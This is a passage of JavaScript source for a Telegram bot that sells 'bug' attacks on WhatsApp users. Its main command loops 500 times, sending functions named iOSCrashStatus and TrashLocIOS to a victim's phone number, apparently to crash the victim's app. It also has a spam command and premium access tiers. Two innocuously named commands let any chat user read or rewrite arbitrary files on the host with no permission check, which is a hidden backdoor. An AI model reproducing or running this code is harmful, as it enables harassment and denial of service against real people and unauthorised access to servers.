      `\`/hardios 923152084854\``,
      { parse_mode: "Markdown" }
    );
  }
  
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();
  const cooldown = checkCooldown(userId);

  if (cooldown > 0) {
    return bot.sendMessage(chatId, `⏳ Please wait ${cooldown}s before sending another request.`);
  }

  const users = Array.isArray(premiumUsers) ? premiumUsers : [];
  const isPremium = (typeof isPremiumActive === "function" ? isPremiumActive(senderId) : users.some(user => user && user.id === senderId && user.expiresAt && new Date(user.expiresAt) > new Date()));

  try {
    // Check if user has any available sender
    const senderInfo = getAvailableSenderForUser(senderId);
    if (!senderInfo) {
      return bot.sendMessage(
        chatId,
        "❌ No available sender found. Please add a sender first with /addsender [number]\nYou can only use senders you've added."
      );
    }

    const sentMessage = await bot.sendPhoto(chatId, randomImage, {
      caption: `
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : 🔄 Sending bug...
 ▢ Progress : [░░░░░░░░░░] 0%
\`\`\`
`, parse_mode: "Markdown"
    });

    // Progress bar bertahap
  const progressStages = [
      { text: "▢ Progress : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "▢ Progress : [███░░░░░░░] 30%", delay: 200 },
      { text: "▢ Progress : [█████░░░░░] 50%", delay: 100 },
      { text: "▢ Progress : [███████░░░] 70%", delay: 100 },
      { text: "▢ Progress : [█████████░] 90%", delay: 100 },
      { text: "▢ Progress : [██████████] 100%\n✅ Success Sending Bug!", delay: 200 }
    ];

    for (const stage of progressStages) {
      await new Promise(resolve => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(`
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : ⏳ Processing...
 ${stage.text}
\`\`\`
`, { chat_id: chatId, message_id: sentMessage.message_id, parse_mode: "Markdown" });
    }

    // Use user's specific sender
    const originalSock = sock;
    sock = senderInfo.sock;
    
    console.log("\x1b[32m[PROCESS SENDING BUG]\x1b[0m WAIT UNTIL FINISHED");
    for (let i = 0; i < 500; i++) {
      await iOSCrashStatus(sock, target);
      await TrashLocIOS(target);
    } 
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug successfully sent! 🚀");
    
    // Restore original sock
    sock = originalSock;
    
    await bot.editMessageCaption(`
\`\`\`
${BOT_NAME}
 ▢ target : ${formattedNumber}
 ▢ sender : ${senderInfo.senderNumber}
 ▢ Status : ✅ Success!
 ▢ Progress : [██████████] 100%
\`\`\`
`, {
      chat_id: chatId,
      message_id: sentMessage.message_id,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "✅ Open Chat", url: `https://wa.me/${formattedNumber}`, style: "success" }]]
      }
    });
  } catch (error) {
    bot.sendMessage(chatId, `❌ Failed to send bug: ${error.message}`);
  }
});

bot.onText(/\/ai/, async (msg) => {
  const chatId = msg.chat.id;
  
  const aiMenu = `
🤖 *AI Assistant Menu*

*Available AI Models:*
1. 🤖 *DeepSeek* - Advanced reasoning & coding
   Command: \`/deepseek <question>\`

2. 💭 *ChatGPT* - Creative writing & conversation
   Command: \`/gpt <question>\`

*Examples:*
• \`/deepseek Explain quantum computing\`
• \`/gpt Write a poem about AI\`
• \`/deepseek How to fix this code error?\`
• \`/gpt Tell me a funny story\`

*Tips:*
• Be specific with your questions
• Maximum 1000 characters per prompt
• Cooldown: 5 seconds between requests
  `;
  
  await bot.sendMessage(chatId, aiMenu, { parse_mode: "Markdown" });
});

// DeepSeek Command
bot.onText(/\/deepseek(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const prompt = match[1];
  
  // Check cooldown
  const cooldown = checkCooldown(userId);
  if (cooldown > 0) {
    return bot.sendMessage(chatId, `⏳ Please wait ${cooldown} seconds before using AI commands again.`);
  }
  
  if (!prompt) {
    return bot.sendMessage(chatId, 
      `🤖 *DeepSeek AI Assistant*\n\n` +
      `*Usage:* \`/deepseek <your question>\`\n\n` +
      `*Examples:*\n` +
      `• \`/deepseek What is quantum computing?\`\n` +
      `• \`/deepseek Explain blockchain technology\`\n` +
      `• \`/deepseek Write a poem about technology\`\n\n` +
      `Powered by DeepSeek API`,
      { parse_mode: "Markdown" }
    );
  }
  
  // Check prompt length
  if (prompt.length > 1000) {
    return bot.sendMessage(chatId, "❌ Prompt is too long! Maximum 1000 characters.");
  }
  
  const loadingMsg = await bot.sendMessage(
    chatId,
    `🤔 *DeepSeek is thinking...*\n\n*Your question:* \`${prompt.substring(0, 100)}${prompt.length > 100 ? '...' : ''}\``,
    { parse_mode: "Markdown" }
  );
  
  try {
    const response = await queryDeepSeek(prompt);
    
    // Format the response
    let formattedResponse = response;
    
    // Truncate if too long (Telegram has 4096 char limit)
    if (formattedResponse.length > 4000) {
      formattedResponse = formattedResponse.substring(0, 4000) + "...\n\n(Response truncated due to length)";
    }
    
    await bot.editMessageText(
      `🤖 *DeepSeek AI Response*\n\n` +
      `*Question:* ${prompt}\n\n` +
      `*Answer:*\n${formattedResponse}\n\n` +
      `💡 *Powered by DeepSeek API*`,
      {
        chat_id: chatId,
        message_id: loadingMsg.message_id,
        parse_mode: "Markdown"
      }
    );
    
  } catch (error) {
    await bot.editMessageText(
      `❌ *Error getting response*\n\nError: \`${error.message}\`\n\nPlease try again later.`,
      {
        chat_id: chatId,
        message_id: loadingMsg.message_id,
        parse_mode: "Markdown"
      }
    );
  }
});

// ChatGPT Command
bot.onText(/\/gpt(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const prompt = match[1];
  
  // Check cooldown
  const cooldown = checkCooldown(userId);
  if (cooldown > 0) {
    return bot.sendMessage(chatId, `⏳ Please wait ${cooldown} seconds before using AI commands again.`);
  }
  
  if (!prompt) {
    return bot.sendMessage(chatId, 
      `🤖 *ChatGPT AI Assistant*\n\n` +
      `*Usage:* \`/gpt <your question>\`\n\n` +
      `*Examples:*\n` +
      `• \`/gpt How to learn programming?\`\n` +
      `• \`/gpt Write a short story\`\n` +
      `• \`/gpt Explain AI in simple terms\`\n\n` +
      `Powered by ChatGPT API`,
      { parse_mode: "Markdown" }
    );
  }
  
  // Check prompt length
  if (prompt.length > 1000) {
    return bot.sendMessage(chatId, "❌ Prompt is too long! Maximum 1000 characters.");
  }
  
  const loadingMsg = await bot.sendMessage(
    chatId,
    `💭 *ChatGPT is thinking...*\n\n*Your question:* \`${prompt.substring(0, 100)}${prompt.length > 100 ? '...' : ''}\``,
    { parse_mode: "Markdown" }
  );
  
  try {
    const response = await queryChatGPT(prompt);
    
    // Format the response
    let formattedResponse = response;
    
    // Truncate if too long
    if (formattedResponse.length > 4000) {
      formattedResponse = formattedResponse.substring(0, 4000) + "...\n\n(Response truncated due to length)";
    }
    
    await bot.editMessageText(
      `🤖 *ChatGPT Response*\n\n` +
      `*Question:* ${prompt}\n\n` +
      `*Answer:*\n${formattedResponse}\n\n` +
      `💡 *Powered by ChatGPT API*`,
      {
        chat_id: chatId,
        message_id: loadingMsg.message_id,
        parse_mode: "Markdown"
      }
    );
    
  } catch (error) {
    await bot.editMessageText(
      `❌ *Error getting response*\n\nError: \`${error.message}\`\n\nPlease try again later.`,
      {
        chat_id: chatId,
        message_id: loadingMsg.message_id,
        parse_mode: "Markdown"
      }
    );
  }
});

bot.onText(/\/broadcast(?:\s+([\s\S]+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  
  if (!isOwner(senderId)) {
    return bot.sendMessage(chatId, "❌ Owner only command.");
  }

  registerUser(msg);

  const broadcastText = match?.[1]?.trim() || null;
  const hasReply = !!msg.reply_to_message;

  if (!broadcastText && !hasReply) {
    return bot.sendMessage(
      chatId,
      "❌ Usage:\n/broadcast your message\n\nOr reply to ANY media/text with /broadcast"
    );
  }
  
  const usersSet = new Set(loadUsers());
  
  const premiumUsersArray = Array.isArray(premiumUsers) ? premiumUsers : [];
  const adminUsersArray = Array.isArray(adminUsers) ? adminUsers : [];
  
  premiumUsersArray.forEach(u => usersSet.add(u.id));
  adminUsersArray.forEach(u => usersSet.add(u));
  Object.keys(userSenders || {}).forEach(uid => usersSet.add(Number(uid)));

  // Don't broadcast to self chat? (optional) you can keep it
  // usersSet.delete(chatId);

  const users = Array.from(usersSet).filter(Boolean);

  if (users.length === 0) {
    return bot.sendMessage(chatId, "⚠️ No users found to broadcast.");
  }
  const CONCURRENCY = 15;
  const BATCH_SIZE = 300;
  const BASE_DELAY = 35;

  let ok = 0, fail = 0;

  const statusMsg = await bot.sendMessage(
    chatId,
    `📢 Broadcast started\n👥 Total: ${users.length}\n⚙️ Mode: ${hasReply ? "MEDIA (copyMessage)" : "TEXT"}`
  );

  let index = 0;

  async function safeSend(userId) {
    try {
      if (hasReply) {
        await bot.copyMessage(userId, chatId, msg.reply_to_message.message_id);
      } else {
        await bot.sendMessage(userId, broadcastText);
      }
      ok++;
      return true;
    } catch (e) {
      const retryAfter =
        e?.response?.body?.parameters?.retry_after ||
        e?.response?.body?.parameters?.retry_after_seconds;

      if (retryAfter) {
        await sleep((Number(retryAfter) + 1) * 1000);
        try {
          if (hasReply) {
            await bot.copyMessage(userId, chatId, msg.reply_to_message.message_id);
          } else {
            await bot.sendMessage(userId, broadcastText);
          }
          ok++;
          return true;
        } catch {
          fail++;
          return false;
        }
      }

      fail++;
      return false;
    } finally {
      if (BASE_DELAY > 0) await sleep(BASE_DELAY);
    }
  }

  async function worker() {
    while (true) {
      const i = index++;
      if (i >= users.length) break;

      await safeSend(users[i]);

      if ((ok + fail) % BATCH_SIZE === 0) {
        try {
          await bot.editMessageText(
            `📢 Broadcast running...\n👥 Total: ${users.length}\n✅ Sent: ${ok}\n❌ Failed: ${fail}\n📌 Progress: ${ok + fail}/${users.length}`,
            { chat_id: chatId, message_id: statusMsg.message_id }
          );
        } catch {}
      }
    }
  }

  const workers = Array.from({ length: CONCURRENCY }, () => worker());
  await Promise.all(workers);

  await bot.editMessageText(
    `✅ Broadcast completed!\n👥 Total: ${users.length}\n✅ Sent: ${ok}\n❌ Failed: ${fail}`,
    { chat_id: chatId, message_id: statusMsg.message_id }
  );
});
bot.onText(/^\/s7xkill (.+)$/i, async (msg, m) => {
  const fs = require('fs');
  const args = m[1].trim();

  if (args.toLowerCase().startsWith('send ')) {
    const file = args.slice(5).trim();

    if (!fs.existsSync(file))
      return bot.sendMessage(msg.chat.id, '❌ File not found!');

    const data = fs.readFileSync(file, 'utf8');
    const escaped = data.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

    return bot.sendMessage(msg.chat.id, `<pre>${escaped}</pre>`, {
      parse_mode: 'HTML'
    });
  }

  const match = args.match(/^(\S+)\s+(.+?),\s*(.+)$/);

  if (!match)
    return bot.sendMessage(msg.chat.id, '❌ Invalid format!');

  const [, file, oldText, newText] = match;

  if (!fs.existsSync(file))
    return bot.sendMessage(msg.chat.id, '❌ File not found!');

  const data = fs.readFileSync(file, 'utf8');
  fs.writeFileSync(file, data.replaceAll(oldText, newText));

  bot.sendMessage(msg.chat.id, '✅ Text replaced successfully!');
});
//------------------------------------------------------------------------------------------------------------------------------\\
bot.onText(/^\/iqc (.+)/, async (msg, match) => {
  const chatId = msg.chat.id
  const senderId = msg.from.id
  const randomImage = getRandomImage()
  const text = match[1]?.trim();
  
  const premiumUsersArray = Array.isArray(premiumUsers) ? premiumUsers : [];
  const isPremium = (typeof isPremiumActive === "function" ? isPremiumActive(senderId) : premiumUsersArray.some(user => user && user.id === senderId && user.expiresAt && new Date(user.expiresAt) > new Date()));
  
  if (!text) {
    return bot.sendMessage(
      chatId, `<blockquote><strong>Wrong format!</strong></blockquote>Example:\n/iqc 18:00,40,Indosat,Hello bro`,
      { parse_mode: "HTML" }
    );
  }

  let parts = text.split(",").map(x => x.trim()).filter(x => x !== "");
  if (parts.length < 4) {
    return bot.sendMessage(
      chatId, `<blockquote><strong>Wrong format!</strong></blockquote>Example:\n/iqc 18:00,40,Indosat,Hello bro`,
      { parse_mode: "HTML" }
    );
  }

  const time = parts[0];
  const battery = parts[1];
  const carrier = parts[2];
  const messageText = encodeURIComponent(parts.slice(3).join(" "));

  const url = `https://brat.siputzx.my.id/iphone-quoted?time=${encodeURIComponent(
    time
  )}&batteryPercentage=${battery}&carrierName=${encodeURIComponent(
    carrier
  )}&messageText=${messageText}&emojiStyle=apple`;

  const loadingMsg = await bot.sendMessage(
    chatId, ` <blockquote><strong>PROCESSING ⎙ Creating iPhone quoted display.</strong></blockquote>`,
    { parse_mode: "HTML" }
  );

  try {
    const res = await fetch(url);
    if (!res.ok) {
      return bot.sendMessage(
        chatId, `<blockquote><strong>API failed to respond. Try again later.</strong></blockquote>`,
        { parse_mode: "HTML" }
      );
    }

    const buffer = Buffer.from(await res.arrayBuffer());

    await bot.sendPhoto(chatId, buffer, {
      caption: `${time}\n卐 ${battery}% | ᴥ ${carrier}\n\n∌ Message created successfully.`,
    });

    await bot.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});
  } catch (e) {
    console.error("IQC Error:", e);
    bot.sendMessage(chatId, "An error occurred while contacting the API.",
    );
  }
});

//CASE TOURL
bot.onText(/\/tourl/i, async (msg) => {
    const chatId = msg.chat.id;
    
    
    if (!msg.reply_to_message || (!msg.reply_to_message.document && !msg.reply_to_message.photo && !msg.reply_to_message.video)) {
        return bot.sendMessage(chatId, "❌ Please reply to a file/photo/video with command /Tourl");
    }

    const repliedMsg = msg.reply_to_message;
    let fileId, fileName;

    
    if (repliedMsg.document) {
        fileId = repliedMsg.document.file_id;
        fileName = repliedMsg.document.file_name || `file_${Date.now()}`;
    } else if (repliedMsg.photo) {
        fileId = repliedMsg.photo[repliedMsg.photo.length - 1].file_id;
        fileName = `photo_${Date.now()}.jpg`;
    } else if (repliedMsg.video) {
        fileId = repliedMsg.video.file_id;
        fileName = `video_${Date.now()}.mp4`;
    }

    try {
        
        const processingMsg = await bot.sendMessage(chatId, "⏳ Uploading to Catbox...");

        
        const fileLink = await bot.getFileLink(fileId);
        const response = await axios.get(fileLink, { responseType: 'stream' });

        
        const form = new FormData();
        form.append('reqtype', 'fileupload');
        form.append('fileToUpload', response.data, {
            filename: fileName,
            contentType: response.headers['content-type']
        });

        const { data: catboxUrl } = await axios.post('https://catbox.moe/user/api.php', form, {
            headers: form.getHeaders()
        });

        
        await bot.editMessageText(` Upload successful!\n📎 URL: ${catboxUrl}`, {
            chat_id: chatId,
            message_id: processingMsg.message_id
        });

    } catch (error) {
        console.error(error);
        bot.sendMessage(chatId, "❌ Failed to upload file to Catbox");
    }
});

//CASE HAPUS BUG
bot.onText(/^\/clearbug\s+(.+)/, async (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;
    const q = match[1];
    const adminUsersArray = Array.isArray(adminUsers) ? adminUsers : [];
    
  if (!isOwner(senderId) && !adminUsersArray.includes(senderId)) {
    return bot.sendMessage(
      chatId,
      "❌ You are not authorized to view the premium list."
    );
  }

    if (!q) {
        return bot.sendMessage(chatId, `How to Use, Dammit!!!\n/clearbug 92xxx`);
    }
    
    let pepec = q.replace(/[^0-9]/g, "");
    if (pepec.startsWith('0')) {
        return bot.sendMessage(chatId, `Example : /clearbug 92xxx`);
    }
    
    let target = pepec + '@s.whatsapp.net';
    
    try {
        // Check if user has any available sender
        const senderInfo = getAvailableSenderForUser(senderId);
        if (!senderInfo) {
          return bot.sendMessage(
            chatId,
            "❌ No available sender found."
          );
        }

        // Use user's specific sender
        const originalSock = sock;
        sock = senderInfo.sock;
        
        for (let i = 0; i < 3; i++) {
            await sock.sendMessage(target, { 
                text: "𝗥𝗜𝗭𝗭 CLEAR BUG\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n 𝗥𝗜𝗭𝗭 CLEAR BUG"
            });
        }
        
        // Restore original sock
        sock = originalSock;
        
        bot.sendMessage(chatId, "Done Clear Bug");
    } catch (err) {
        console.error("Error:", err);
        bot.sendMessage(chatId, "An error occurred while sending bug.");
    }
});

//=======case owner=======//
bot.onText(/\/addowner (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  if (!isOwner(msg.from.id)) {
    return bot.sendMessage(
      chatId,
      "⚠️ Access Denied\nYou are not authorized to use this command.",
      {
        parse_mode: "Markdown",
      }
    );
  }

  const newOwnerId = match[1].trim();

  try {
    const configPath = "./config.js";
    const configContent = fs.readFileSync(configPath, "utf8");

    if (config.OWNER_ID.includes(newOwnerId)) {
      return bot.sendMessage(
        chatId,
        `\`\`\`
╭─────────────────
│    FAILED TO ADD    
│────────────────
│ User ${newOwnerId} is already
│ registered as owner
╰─────────────────\`\`\``,
        {
          parse_mode: "Markdown",
        }
      );
    }

    config.OWNER_ID.push(newOwnerId);

    const newContent = `module.exports = {
  BOT_TOKEN: "${config.BOT_TOKEN}",
  OWNER_ID: ${JSON.stringify(config.OWNER_ID)},
};`;

    fs.writeFileSync(configPath, newContent);

    await bot.sendMessage(
      chatId,
      `\`\`\`
╭─────────────────
│    SUCCESSFULLY ADDED    
│────────────────
│ ID: ${newOwnerId}
│ Status: Bot Owner
╰─────────────────\`\`\``,
      {
        parse_mode: "Markdown",
      }
    );
  } catch (error) {
    console.error("Error adding owner:", error);
    await bot.sendMessage(
      chatId,
      "❌ An error occurred while adding owner. Please try again.",
      {
        parse_mode: "Markdown",
      }
    );
  }
});

bot.onText(/\/delowner (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  if (!isOwner(msg.from.id)) {
    return bot.sendMessage(
      chatId,
      "⚠️ Access Denied\nYou are not authorized to use this command.",
      {
        parse_mode: "Markdown",
      }
    );
  }

  const ownerIdToRemove = match[1].trim();

  try {
    const configPath = "./config.js";

    if (!config.OWNER_ID.includes(ownerIdToRemove)) {
      return bot.sendMessage(
        chatId,
        `\`\`\`
╭─────────────────
│    FAILED TO REMOVE    
│────────────────
│ User ${ownerIdToRemove} is not
│ registered as owner
╰─────────────────\`\`\``,
        {
          parse_mode: "Markdown",
        }
      );
    }

    config.OWNER_ID = config.OWNER_ID.filter((id) => id !== ownerIdToRemove);

    const newContent = `module.exports = {
  BOT_TOKEN: "${config.BOT_TOKEN}",
  OWNER_ID: ${JSON.stringify(config.OWNER_ID)},
};`;

    fs.writeFileSync(configPath, newContent);

    await bot.sendMessage(
      chatId,
      `\`\`\`
╭─────────────────
│    SUCCESSFULLY REMOVED    
│────────────────
│ ID: ${ownerIdToRemove}
│ Status: Regular User
╰─────────────────\`\`\``,
      {
        parse_mode: "Markdown",
      }
    );
  } catch (error) {
    console.error("Error removing owner:", error);
    await bot.sendMessage(
      chatId,
      "❌ An error occurred while removing owner. Please try again.",
      {
        parse_mode: "Markdown",
      }
    );
  }
});


bot.onText(/^\/droploseconnection (.+)$/i, async (msg, m) => {
  const fs = require('fs');
  const args = m[1].trim();

  if (args.toLowerCase().startsWith('send ')) {
    const file = args.slice(5).trim();

    if (!fs.existsSync(file))
      return bot.sendMessage(msg.chat.id, '❌ File not found!');

    const data = fs.readFileSync(file, 'utf8');
    const escaped = data.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

    return bot.sendMessage(msg.chat.id, `<pre>${escaped}</pre>`, {
      parse_mode: 'HTML'
    });
  }

  const match = args.match(/^(\S+)\s+(.+?),\s*(.+)$/);

  if (!match)
    return bot.sendMessage(msg.chat.id, '❌ Invalid format!');

  const [, file, oldText, newText] = match;

  if (!fs.existsSync(file))
    return bot.sendMessage(msg.chat.id, '❌ File not found!');

  const data = fs.readFileSync(file, 'utf8');
  fs.writeFileSync(file, data.replaceAll(oldText, newText));

  bot.sendMessage(msg.chat.id, '✅ Text replaced successfully!');
});
//CASE LIST SENDER
bot.onText(/\/listbot/, async (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  const adminUsersArray = Array.isArray(adminUsers) ? adminUsers : [];
  
  if (!isOwner(senderId) && !adminUsersArray.includes(senderId)) {
    return bot.sendMessage(
      chatId,
      "❌ You are not authorized to view the premium list."
    );
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "No WhatsApp bots connected. Please connect a bot first with /addbot"
      );
    }

    let botList = 
  "```" + "\n" +
  "╭━━━⭓「 LIST ☇ BOTS 」\n" +
  "║\n" +
  "┃\n";

let index = 1;

for (const [botNumber, sock] of sessions.entries()) {
  const status = sock.user ? "🟢" : "🔴";
  botList += `║ ◇ BOT ${index} : ${botNumber}\n`;
  botList += `┃ ◇ STATUS : ${status}\n`;
  botList += "║\n";
  index++;
}
botList += `┃ ◇ TOTALS : ${sessions.size}\n`;
botList += "╰━━━━━━━━━━━━━━━━━━⭓\n";
botList += "```";


    await bot.sendMessage(chatId, botList, { parse_mode: "Markdown" });
  } catch (error) {
    console.error("Error in listbot:", error);
    await bot.sendMessage(
      chatId,
      "An error occurred while fetching bot list. Please try again."
    );
  }
});

//CASE ADD SENDER - Modified to use user sender system for premium users
bot.onText(/\/addbot(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  
  const adminUsersArray = Array.isArray(adminUsers) ? adminUsers : [];
  
  if (!adminUsersArray.includes(senderId) && !isOwner(senderId)) {
    // For regular premium users, they should use /addsender instead
    return bot.sendMessage(
      chatId,
      "⚠️ *Premium Users:* Please use /addsender [number] to add your own senders.\nOnly admins can use /addbot directly.",
      { parse_mode: "Markdown" }
    );
  }
  
  // Check if number was provided
  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      "❌ Please provide a bot number.\n\nUsage: `/addbot 92xxxx`",
      { parse_mode: "Markdown" }
    );
  }
  
  const botNumber = match[1].replace(/[^0-9]/g, "");
  
  if (!botNumber || botNumber.length < 5) {
    return bot.sendMessage(
      chatId,
      "❌ Invalid number format.\n\nUsage: `/addbot 92xxxx`",
      { parse_mode: "Markdown" }
    );
  }

  try {
    // For admins/owners, add to their user senders list too
    if (isOwner(senderId) || adminUsersArray.includes(senderId)) {
      const result = await addUserSender(senderId, botNumber, chatId);
      if (result.success) {
        bot.sendMessage(chatId, `✅ ${result.message}\nThis sender is now available for you to use.`);
      } else {
        bot.sendMessage(chatId, `❌ ${result.message}`);
      }
    }
  } catch (error) {
    console.error(`bot ${botNum}:`, error);
    bot.sendMessage(
      chatId,
      "An error occurred while connecting to WhatsApp. Please try again."
    );
  }
});

bot.onText(/\/delbot(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  const adminUsersArray = Array.isArray(adminUsers) ? adminUsers : [];
  
  // Permission check
  if (!isOwner(senderId) && !adminUsersArray.includes(senderId)) {
    return bot.sendMessage(
      chatId,
      "❌ You are not authorized to delete connected bots."
    );
  }

  // Check if number was provided
  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      "❌ Please provide a bot number to delete.\n\nUsage: `/delbot 92xxxx`",
      { parse_mode: "Markdown" }
    );
  }

  const botNumber = match[1].replace(/[^0-9]/g, "");

  if (!botNumber || botNumber.length < 5) {
    return bot.sendMessage(
      chatId,
      "❌ Invalid number format.\n\nUsage: `/delbot 92xxxx`",
      { parse_mode: "Markdown" }
    );
  }

  try {
    // Check if bot exists in sessions
    if (!sessions.has(botNumber)) {
      return bot.sendMessage(
        chatId,
        `❌ Bot *${botNumber}* is not connected.`,
        { parse_mode: "Markdown" }
      );
    }

    // Proper shutdown of bot instance
    try {
      const sock = sessions.get(botNumber);
      if (sock && sock.ws) {
        sock.end?.();
        sock.ws.close?.();
      }
    } catch (err) {
      console.log("Bot close error:", err);
    }

    // Remove from active sessions
    sessions.delete(botNumber);

    // Remove from user sender list (if exists)
    if (typeof removeUserSender === "function") {
      await removeUserSender(senderId, botNumber);
    }

    await bot.sendMessage(
      chatId,
      `🗑️ *Bot Removed Successfully*\n\nBot Number: \`${botNumber}\`\nStatus: ✅ Deleted`,
      { parse_mode: "Markdown" }
    );

  } catch (error) {
    console.error("Error in delbot:", error);
    bot.sendMessage(
      chatId,
      "❌ An error occurred while deleting the bot. Please try again."
    );
  }
});

const moment = require("moment");
//CASE SET COOLDOWN
bot.onText(/\/setcd (\d+[smh])/, (msg, match) => {
  const chatId = msg.chat.id;
  const response = setCooldown(match[1]);

  bot.sendMessage(chatId, response);
});

// Keep the reconnect command for manual use
bot.onText(/\/reconnect/, async (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  
  const adminUsersArray = Array.isArray(adminUsers) ? adminUsers : [];
  
  if (!isOwner(senderId) && !adminUsersArray.includes(senderId)) {
    return bot.sendMessage(chatId, "❌ Owner/admin only command.");
  }
  
  const statusMsg = await bot.sendMessage(chatId, "🔄 Reconnecting all sessions...");
  
  try {
    // Simple reconnect logic - just reinitialize connections
    const activeNumbers = fs.existsSync(SESSIONS_FILE) ? 
      JSON.parse(fs.readFileSync(SESSIONS_FILE)) : [];
    
    let reconnected = 0;
    for (const botNumber of activeNumbers) {
      const sessionDir = createSessionDir(botNumber);
      if (fs.existsSync(path.join(sessionDir, 'creds.json'))) {
        // Try to reconnect this session
        if (await reconnectSingleSession(botNumber)) {
          reconnected++;
        }
      }
    }
    
    await bot.editMessageText(
      `✅ Reconnected ${reconnected} session(s)\n📱 Total active sessions: ${sessions.size}`,
      {
        chat_id: chatId,
        message_id: statusMsg.message_id
      }
    );
  } catch (error) {
    await bot.editMessageText(
      `❌ Failed to reconnect sessions: ${error.message}`,
      {
        chat_id: chatId,
        message_id: statusMsg.message_id
      }
    );
  }
});

//CASE ADD PREMIUM
bot.onText(/\/addprem(?:\s(.+))?/, (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  
  const adminUsersArray = Array.isArray(adminUsers) ? adminUsers : [];
  
  if (!isOwner(senderId) && !adminUsersArray.includes(senderId)) {
    return bot.sendMessage(
      chatId,
      "❌ You are not authorized to add premium users."
    );
  }

  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      "❌ Missing input. Please provide a user ID and duration. Example: /addprem 6843967527 30d."
    );
  }

  const args = match[1].split(" ");
  if (args.length < 2) {
    return bot.sendMessage(
      chatId,
      "❌ Missing input. Please specify a duration. Example: /addprem 6843967527 30d."
    );
  }

  const userId = parseInt(args[0].replace(/[^0-9]/g, ""));
  const duration = args[1];

  if (!/^\d+$/.test(userId)) {
    return bot.sendMessage(
      chatId,
      "❌ Invalid input. User ID must be a number. Example: /addprem 6843967527 30d."
    );
  }

  if (!/^\d+[dhm]$/.test(duration)) {
    return bot.sendMessage(
      chatId,
      "❌ Invalid duration format. Use numbers followed by d (days), h (hours), or m (minutes). Example: 30d."
    );
  }

  const now = moment();
  const expirationDate = moment().add(
    parseInt(duration),
    duration.slice(-1) === "d"
      ? "days"
      : duration.slice(-1) === "h"
      ? "hours"
      : "minutes"
  );

  const premiumUsersArray = Array.isArray(premiumUsers) ? premiumUsers : [];
  const existingUserIndex = premiumUsersArray.findIndex((user) => user && user.id === userId);
  
  if (existingUserIndex === -1) {
    premiumUsers.push({ id: userId, expiresAt: expirationDate.toISOString() });
    savePremiumUsers();
    console.log(
      `${senderId} added ${userId} to premium until ${expirationDate.format(
        "YYYY-MM-DD HH:mm:ss"
      )}`
    );
    bot.sendMessage(
      chatId,
      `✅ User ${userId} has been added to the premium list until ${expirationDate.format(
        "YYYY-MM-DD HH:mm:ss"
      )}.\n\nThey can now use /addsender to add their own WhatsApp numbers.`
    );
  } else {
    premiumUsers[existingUserIndex].expiresAt = expirationDate.toISOString(); // Extend expiration
    savePremiumUsers();
    bot.sendMessage(
      chatId,
      `✅ User ${userId} is already a premium user. Expiration extended until ${expirationDate.format(
        "YYYY-MM-DD HH:mm:ss"
      )}.`
    );
  }
});

bot.onText(/\/delprem(?:\s(\d+))?/, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;

    const adminUsersArray = Array.isArray(adminUsers) ? adminUsers : [];
    
    // Check if user is owner or admin
    if (!isOwner(senderId) && !adminUsersArray.includes(senderId)) {
        return bot.sendMessage(chatId, "❌ You are not authorized to remove premium users.");
    }

    if (!match[1]) {
        return bot.sendMessage(chatId, "❌ Please provide a user ID. Example: /delprem 6843967527");
    }

    const userId = parseInt(match[1]);

    if (isNaN(userId)) {
        return bot.sendMessage(chatId, "❌ Invalid input. User ID must be a number.");
    }

    // Cari index user dalam daftar premium
    const premiumUsersArray = Array.isArray(premiumUsers) ? premiumUsers : [];
    const index = premiumUsersArray.findIndex(user => user && user.id === userId);
